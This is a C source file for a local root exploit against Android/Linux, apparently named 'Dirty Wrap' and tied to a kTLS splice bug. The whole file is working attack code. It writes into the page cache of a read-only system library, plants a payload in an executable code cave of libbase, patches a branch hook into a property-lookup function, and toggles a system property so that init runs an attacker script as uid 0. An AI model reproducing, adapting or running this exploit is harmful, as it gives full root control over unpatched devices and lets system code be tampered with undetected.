/*
 * CVE-2026-145930 (Dirty Wrap) page-cache write + libbase hook installation.
 *
 * The primitive: tls_sw_sendmsg_locked() clones space and copies plaintext
 * starting at sg.curr/sg.copybreak.  splice() leaves sg.curr = sg.end, which
 * is wrong when sk_msg_clone() extends the last element instead of appending;
 * sk_msg_memcopy_from_iter() then wraps around the ring and writes into the
 * spliced page — the page cache of a file opened O_RDONLY.
 */
#define _GNU_SOURCE
#include "profile.h"
#include "uar_params.h"

#include <arpa/inet.h>
#include <elf.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/tls.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <unistd.h>

#ifndef TCP_ULP
#define TCP_ULP 31
#endif
#ifndef SPLICE_F_MORE
#define SPLICE_F_MORE 4
#endif
#ifndef MSG_MORE
#define MSG_MORE 0x8000
#endif

#include "dw_payload.h"

#define DW_BRANCH_FROM_SITE 0x14000000U
#define DW_LOCK_SENTINEL    "/data/local/tmp/uhidroot/.dw_fired"
#define DW_SCRIPT_SENTINEL  "/data/local/tmp/uhidroot/root.sh"

/* ------------------------------------------------------------------ */
/* Page-cache write primitive                                          */
/* ------------------------------------------------------------------ */

static int dw_setup_tls_socket(int *peer_out)
{
    int ls, sock, peer;
    struct sockaddr_in a;
    socklen_t alen = sizeof(a);
    struct tls12_crypto_info_aes_gcm_128 ci;

    ls = socket(AF_INET, SOCK_STREAM, 0);
    if (ls < 0)
        return -1;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (bind(ls, (struct sockaddr *)&a, sizeof(a)) || listen(ls, 1) ||
        getsockname(ls, (struct sockaddr *)&a, &alen)) {
        close(ls);
        return -2;
    }
    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0 || connect(sock, (struct sockaddr *)&a, sizeof(a))) {
        close(ls);
        if (sock >= 0) close(sock);
        return -3;
    }
    peer = accept(ls, NULL, NULL);
    close(ls);
    if (peer < 0) {
        close(sock);
        return -4;
    }
    if (setsockopt(sock, IPPROTO_TCP, TCP_ULP, "tls", 4)) {
        close(sock); close(peer);
        return -5;
    }
    memset(&ci, 0, sizeof(ci));
    ci.info.version = TLS_1_2_VERSION;
    ci.info.cipher_type = TLS_CIPHER_AES_GCM_128;
    if (setsockopt(sock, SOL_TLS, TLS_TX, &ci, sizeof(ci))) {
        close(sock); close(peer);
        return -6;
    }
    *peer_out = peer;
    return sock;
}

/* Overwrite len bytes at file_off in target (open O_RDONLY) through the kTLS bug. */
static int dw_write_range(int target, off_t file_off, const unsigned char *payload,
                          size_t len)
{
    int sock = -1, peer = -1, pfd[2] = {-1, -1}, sv[2] = {-1, -1};
    int rc = -1;
    size_t pos = 0;
    unsigned char rbuf[4096];
    unsigned char *check = NULL;

    sock = dw_setup_tls_socket(&peer);
    if (sock < 0)
        return -1;
    if (pipe(pfd) || socketpair(AF_UNIX, SOCK_STREAM, 0, sv))
        goto out;

    while (pos < len) {
        off_t cur = file_off + (off_t)pos;
        size_t n = len - pos;
        size_t page_rem = (size_t)g_profile.page_size - (size_t)(cur & (g_profile.page_size - 1));
        loff_t off = (loff_t)cur;

        if (n > page_rem)
            n = page_rem;
        if (splice(target, &off, pfd[1], NULL, n, 0) != (ssize_t)n)
            goto out;
        if (splice(pfd[0], NULL, sock, NULL, n, SPLICE_F_MORE) != (ssize_t)n)
            goto out;
        if (send(sv[0], "CCCCCCCCCCCCCCCC", 16, 0) != 16)
            goto out;
        if (splice(sv[1], NULL, pfd[1], NULL, 16, 0) != 16)
            goto out;
        if (splice(pfd[0], NULL, sock, NULL, 16, SPLICE_F_MORE) != 16)
            goto out;
        if (send(sock, payload + pos, n, MSG_MORE) != (ssize_t)n)
            goto out;
        if (send(sock, "Z", 1, 0) != 1)
            goto out;
        (void)recv(peer, rbuf, sizeof(rbuf), MSG_DONTWAIT);
        pos += n;
    }
    check = malloc(len);
    if (check && pread(target, check, len, file_off) == (ssize_t)len &&
        memcmp(check, payload, len) == 0)
        rc = 0;
out:
    free(check);
    if (sv[0] >= 0) close(sv[0]);
    if (sv[1] >= 0) close(sv[1]);
    if (pfd[0] >= 0) close(pfd[0]);
    if (pfd[1] >= 0) close(pfd[1]);
    if (peer >= 0) close(peer);
    if (sock >= 0) close(sock);
    return rc;
}

/* ------------------------------------------------------------------ */
/* ELF64 helpers: PT_LOAD address mapping + dynamic symbol lookup      */
/* ------------------------------------------------------------------ */

struct elf_file {
    int fd;
    Elf64_Ehdr eh;
    Elf64_Phdr *ph;
    size_t phnum;
    off_t size;
};

static int elf_open(struct elf_file *e, const char *path)
{
    memset(e, 0, sizeof(*e));
    e->fd = open(path, O_RDONLY);
    if (e->fd < 0)
        return -1;
    e->size = lseek(e->fd, 0, SEEK_END);
    if (e->size <= 0 || pread(e->fd, &e->eh, sizeof(e->eh), 0) != (ssize_t)sizeof(e->eh) ||
        memcmp(e->eh.e_ident, ELFMAG, SELFMAG) != 0 ||
        e->eh.e_ident[EI_CLASS] != ELFCLASS64) {
        close(e->fd);
        return -2;
    }
    if (e->eh.e_phnum == 0 || e->eh.e_phentsize != sizeof(Elf64_Phdr)) {
        close(e->fd);
        return -3;
    }
    e->ph = calloc(e->eh.e_phnum, sizeof(Elf64_Phdr));
    if (!e->ph) {
        close(e->fd);
        return -4;
    }
    e->phnum = e->eh.e_phnum;
    if (pread(e->fd, e->ph, e->phnum * sizeof(Elf64_Phdr), (off_t)e->eh.e_phoff) !=
        (ssize_t)(e->phnum * sizeof(Elf64_Phdr))) {
        free(e->ph);
        close(e->fd);
        return -5;
    }
    return 0;
}

static void elf_close(struct elf_file *e)
{
    if (e->fd >= 0) close(e->fd);
    free(e->ph);
    e->ph = NULL;
    e->fd = -1;
}

static int elf_vaddr_to_off(const struct elf_file *e, uint64_t vaddr, off_t *off_out)
{
    for (size_t i = 0; i < e->phnum; i++) {
        const Elf64_Phdr *ph = &e->ph[i];
        if (ph->p_type != PT_LOAD)
            continue;
        if (vaddr >= ph->p_vaddr && vaddr < ph->p_vaddr + ph->p_filesz) {
            *off_out = (off_t)ph->p_offset + (off_t)(vaddr - ph->p_vaddr);
            return 0;
        }
    }
    return -1;
}

static int elf_read_va(const struct elf_file *e, uint64_t vaddr, void *buf, size_t len)
{
    off_t off;
    if (elf_vaddr_to_off(e, vaddr, &off) != 0)
        return -1;
    if ((off_t)len > e->size - off)
        return -1;
    return pread(e->fd, buf, len, off) == (ssize_t)len ? 0 : -1;
}

/* Find an exported symbol whose name starts with prefix; returns its vaddr. */
static int elf_find_symbol(const struct elf_file *e, const char *prefix, uint64_t *vaddr_out)
{
    uint64_t dyn_off = 0, dyn_sz = 0;
    for (size_t i = 0; i < e->phnum; i++) {
        if (e->ph[i].p_type == PT_DYNAMIC) {
            dyn_off = e->ph[i].p_offset;
            dyn_sz = e->ph[i].p_filesz;
            break;
        }
    }
    if (!dyn_off || dyn_sz == 0)
        return -1;
    size_t n = dyn_sz / sizeof(Elf64_Dyn);
    Elf64_Dyn *dyn = calloc(n, sizeof(Elf64_Dyn));
    if (!dyn)
        return -2;
    if (pread(e->fd, dyn, dyn_sz, (off_t)dyn_off) != (ssize_t)dyn_sz) {
        free(dyn);
        return -3;
    }
    uint64_t symtab = 0, strtab = 0, hash = 0, strsz = 0, syment = sizeof(Elf64_Sym);
    for (size_t i = 0; i < n && dyn[i].d_tag != DT_NULL; i++) {
        switch (dyn[i].d_tag) {
        case DT_SYMTAB: symtab = dyn[i].d_un.d_ptr; break;
        case DT_STRTAB: strtab = dyn[i].d_un.d_ptr; break;
        case DT_STRSZ:  strsz = dyn[i].d_un.d_val; break;
        case DT_SYMENT: syment = dyn[i].d_un.d_val; break;
        case DT_HASH:   hash = dyn[i].d_un.d_ptr; break;
        default: break;
        }
    }
    free(dyn);
    if (!symtab || !strtab || !strsz || !syment || syment < sizeof(Elf64_Sym))
        return -4;
    uint64_t count = 0;
    if (hash) {
        uint32_t hdr[2];
        if (elf_read_va(e, hash, hdr, sizeof(hdr)) == 0)
            count = hdr[1];
    }
    if (!count || count > 262144)
        count = 65536;

    size_t plen = strlen(prefix);
    char name[512];
    for (uint64_t i = 0; i < count; i++) {
        Elf64_Sym sym;
        if (elf_read_va(e, symtab + i * syment, &sym, sizeof(sym)) != 0)
            break;
        if (sym.st_name == 0 || sym.st_name >= strsz || sym.st_value == 0)
            continue;
        if (sym.st_shndx == SHN_UNDEF)
            continue;
        if (sym.st_name + plen >= strsz)
            continue;
        /* Read the string via its strtab vaddr; cap at name buffer. */
        size_t maxn = sizeof(name) - 1;
        size_t avail = strsz - sym.st_name;
        if (avail < maxn) maxn = avail;
        if (elf_read_va(e, strtab + sym.st_name, name, maxn) != 0)
            continue;
        name[maxn] = 0;
        if (strncmp(name, prefix, plen) == 0) {
            *vaddr_out = sym.st_value;
            return 0;
        }
    }
    return -5;
}

/* RX tail cave: zero bytes in the page-rounded tail of an executable PT_LOAD. */
static int elf_find_rx_cave(const struct elf_file *e, size_t need,
                            uint64_t *vaddr_out, off_t *off_out, size_t *avail_out)
{
    size_t page = g_profile.page_size ? g_profile.page_size : 4096;
    for (size_t i = 0; i < e->phnum; i++) {
        const Elf64_Phdr *ph = &e->ph[i];
        if (ph->p_type != PT_LOAD || !(ph->p_flags & PF_X))
            continue;
        off_t start = (off_t)((ph->p_offset + ph->p_filesz + 3) & ~3ULL);
        off_t page_end = (off_t)((ph->p_offset + ph->p_filesz + page - 1) & ~(uint64_t)(page - 1));
        if (page_end > e->size)
            page_end = e->size;
        if (page_end <= start)
            continue;
        size_t span = (size_t)(page_end - start);
        unsigned char *buf = malloc(span);
        if (!buf)
            continue;
        if (pread(e->fd, buf, span, start) == (ssize_t)span) {
            size_t run = 0, best_start = 0, best_len = 0;
            for (size_t j = 0; j < span; j++) {
                if (buf[j] == 0) {
                    if (run == 0) best_start = j;
                    run++;
                    if (run > best_len) best_len = run;
                } else {
                    run = 0;
                }
            }
            if (best_len >= need) {
                *vaddr_out = ph->p_vaddr + (uint64_t)((start + (off_t)best_start) - (off_t)ph->p_offset);
                *off_out = start + (off_t)best_start;
                *avail_out = best_len;
                free(buf);
                return 0;
            }
        }
        free(buf);
    }
    return -1;
}

/* Instructions safe to displace at the hook site (no PC-relative effects). */
static int dw_insn_displaceable(uint32_t insn)
{
    if (insn == 0xd503233fU || insn == 0xd503237fU || /* paciasp/pacibsp */
        insn == 0xd503245fU || insn == 0xd503249fU || /* bti c / bti j */
        insn == 0xd503201fU)                          /* nop */
        return 1;
    uint32_t op0 = insn >> 25;
    /* BL/B: bits [31:26] = 000101/100101 */
    if (((insn >> 26) & 0x3f) == 0x05 || ((insn >> 26) & 0x3f) == 0x25)
        return 0;
    /* ADR/ADRP: [28:24] = 10000 */
    if (((insn >> 24) & 0x1f) == 0x10)
        return 0;
    /* LDR literal: [29:24] = 011000 / 011100 / 010111 etc */
    if (((insn >> 24) & 0x3f) == 0x18 || ((insn >> 24) & 0x3f) == 0x1c ||
        ((insn >> 24) & 0x3f) == 0x17 || ((insn >> 24) & 0x3f) == 0x1b)
        return 0;
    /* CBZ/CBNZ [31:25] = 0110100/0110101, TBZ/TBNZ = 0110110/0110111 */
    if (op0 == 0x34 || op0 == 0x35 || op0 == 0x36 || op0 == 0x37)
        return 0;
    return 1;
}

static int dw_encode_b(uint64_t from_vaddr, uint64_t to_vaddr, uint32_t *out)
{
    int64_t delta = (int64_t)to_vaddr - (int64_t)from_vaddr;
    if (delta & 3)
        return -1;
    int64_t imm = delta >> 2;
    if (imm < -(1LL << 25) || imm >= (1LL << 25))
        return -1;
    *out = DW_BRANCH_FROM_SITE | ((uint32_t)imm & 0x03ffffffU);
    return 0;
}

/* Patch string placeholder in payload if it fits, else keep default. */
static int dw_payload_set_path(unsigned char *payload, size_t plen,
                               const char *sentinel, const char *replacement)
{
    size_t slen = strlen(sentinel);
    for (size_t i = 0; i + slen + 1 <= plen; i++) {
        if (memcmp(payload + i, sentinel, slen + 1) == 0) {
            /* written slot is 64 zero bytes after the default path */
            size_t maxlen = slen + 64;
            size_t rlen = strlen(replacement);
            if (rlen > maxlen)
                return -1;
            memset(payload + i, 0, maxlen + 1);
            memcpy(payload + i, replacement, rlen);
            return 0;
        }
    }
    return -2;
}

static int wait_for_file(const char *path, int timeout_ms)
{
    int waited = 0;
    while (waited < timeout_ms) {
        if (access(path, R_OK) == 0)
            return 0;
        usleep(100000);
        waited += 100;
    }
    return -1;
}

static int dw_run_cmd(const char *path, const char *a1, const char *a2)
{
    pid_t p = fork();
    if (p < 0)
        return -1;
    if (p == 0) {
        char *argv[4];
        int n = 0;
        argv[n++] = (char *)path;
        if (a1) argv[n++] = (char *)a1;
        if (a2) argv[n++] = (char *)a2;
        argv[n] = NULL;
        execv(path, argv);
        _exit(127);
    }
    int st = 0;
    if (waitpid(p, &st, 0) < 0)
        return -1;
    return WIFEXITED(st) ? WEXITSTATUS(st) : -1;
}

/* ------------------------------------------------------------------ */
/* Install the libbase hook and trigger init                           */
/* ------------------------------------------------------------------ */

int dw_try_root(void)
{
    struct elf_file e;
    uint64_t sym_vaddr = 0, cave_vaddr = 0;
    off_t cave_off = 0, hook_off = 0;
    size_t cave_avail = 0;
    unsigned char *payload = NULL;
    size_t plen = sizeof(dw_payload);
    uint32_t orig_insn = 0;
    int target = -1, rc = -1;

    if (elf_open(&e, g_profile.dw_libbase_path) != 0) {
        fprintf(stderr, "[-] dirtywrap: cannot open %s: %s\n", g_profile.dw_libbase_path,
                strerror(errno));
        return -1;
    }
    if (elf_find_symbol(&e, g_profile.dw_getproperty_symbol, &sym_vaddr) != 0) {
        fprintf(stderr, "[-] dirtywrap: symbol %s not found in %s\n",
                g_profile.dw_getproperty_symbol, g_profile.dw_libbase_path);
        goto out;
    }
    if (g_profile.dw_libbase_hook_off) {
        sym_vaddr = g_profile.dw_libbase_hook_off;
    }
    if (g_profile.dw_libbase_cave_off) {
        cave_vaddr = g_profile.dw_libbase_cave_off;
        if (elf_vaddr_to_off(&e, cave_vaddr, &cave_off) != 0) {
            fprintf(stderr, "[-] dirtywrap: configured cave is not mapped\n");
            goto out;
        }
        cave_avail = plen;
    } else if (elf_find_rx_cave(&e, plen, &cave_vaddr, &cave_off, &cave_avail) != 0) {
        fprintf(stderr, "[-] dirtywrap: no RX cave of %zu bytes in %s\n", plen,
                g_profile.dw_libbase_path);
        goto out;
    }

    /* Find a safe instruction to displace at the symbol entry (up to 8 insns). */
    int site_found = 0;
    for (int k = 0; k < 8; k++) {
        uint64_t va = sym_vaddr + (uint64_t)k * 4;
        if (elf_vaddr_to_off(&e, va, &hook_off) != 0)
            break;
        if (pread(e.fd, &orig_insn, 4, hook_off) != 4)
            break;
        if (dw_insn_displaceable(orig_insn)) {
            sym_vaddr = va;
            site_found = 1;
            break;
        }
    }
    if (!site_found) {
        fprintf(stderr, "[-] dirtywrap: no displaceable prologue instruction at %s\n",
                g_profile.dw_getproperty_symbol);
        goto out;
    }

    payload = malloc(plen);
    if (!payload)
        goto out;
    memcpy(payload, dw_payload, plen);

    /* Patch path strings and the two sentinel words. */
    char script[160], lockf[160];
    snprintf(script, sizeof(script), "%s/root.sh", g_profile.ksu_workdir);
    snprintf(lockf, sizeof(lockf), "%s/.dw_fired", g_profile.ksu_workdir);
    if (dw_payload_set_path(payload, plen, DW_SCRIPT_SENTINEL, script) != 0 ||
        dw_payload_set_path(payload, plen, DW_LOCK_SENTINEL, lockf) != 0) {
        fprintf(stderr, "[-] dirtywrap: payload path placeholder missing\n");
        goto out;
    }
    int patched = 0;
    for (size_t i = 0; i + 4 <= plen; i += 4) {
        uint32_t w;
        memcpy(&w, payload + i, 4);
        if (w == 0xdead0001U) {
            memcpy(payload + i, &orig_insn, 4);
            patched |= 1;
        } else if (w == 0xdead0002U) {
            uint64_t word_va = cave_vaddr + i;
            uint32_t br;
            if (dw_encode_b(word_va, sym_vaddr + 4, &br) != 0) {
                fprintf(stderr, "[-] dirtywrap: return branch out of range\n");
                goto out;
            }
            memcpy(payload + i, &br, 4);
            patched |= 2;
        }
    }
    if (patched != 3) {
        fprintf(stderr, "[-] dirtywrap: payload sentinels not found\n");
        goto out;
    }

    target = open(g_profile.dw_libbase_path, O_RDONLY);
    if (target < 0) {
        fprintf(stderr, "[-] dirtywrap: open %s failed: %s\n", g_profile.dw_libbase_path,
                strerror(errno));
        goto out;
    }

    /* crescent cave first, then the 4-byte branch at the hook site */
    if (dw_write_range(target, cave_off, payload, plen) != 0) {
        fprintf(stderr, "[-] dirtywrap: cave page-cache write failed\n");
        goto out;
    }
    uint32_t branch;
    if (dw_encode_b(sym_vaddr, cave_vaddr, &branch) != 0) {
        fprintf(stderr, "[-] dirtywrap: hook branch out of range\n");
        goto out;
    }
    if (dw_write_range(target, hook_off, (const unsigned char *)&branch, 4) != 0) {
        fprintf(stderr, "[-] dirtywrap: hook page-cache write failed\n");
        goto out;
    }
    fprintf(stderr, "[+] dirtywrap: patched %s site=0x%llx cave=0x%llx (%zu bytes)\n",
            g_profile.dw_libbase_path, (unsigned long long)sym_vaddr,
            (unsigned long long)cave_vaddr, plen);

    unlink(lockf);
    char done[160];
    snprintf(done, sizeof(done), "%s/ROOT_DONE", g_profile.ksu_workdir);
    unlink(done);

    /* Trigger init's GetProperty call by toggling the configured property. */
    dw_run_cmd("/system/bin/setprop", g_profile.dw_trigger_prop, "0");
    usleep(200000);
    dw_run_cmd("/system/bin/setprop", g_profile.dw_trigger_prop, "1");

    if (wait_for_file(done, 8000) != 0) {
        fprintf(stderr, "[-] dirtywrap: trigger did not reach init (missing %s)\n", done);
        goto out;
    }
    fprintf(stderr, "[+] dirtywrap: uid-0 handover script ran in init domain\n");
    rc = 0;
out:
    if (target >= 0) close(target);
    free(payload);
    elf_close(&e);
    return rc;
}
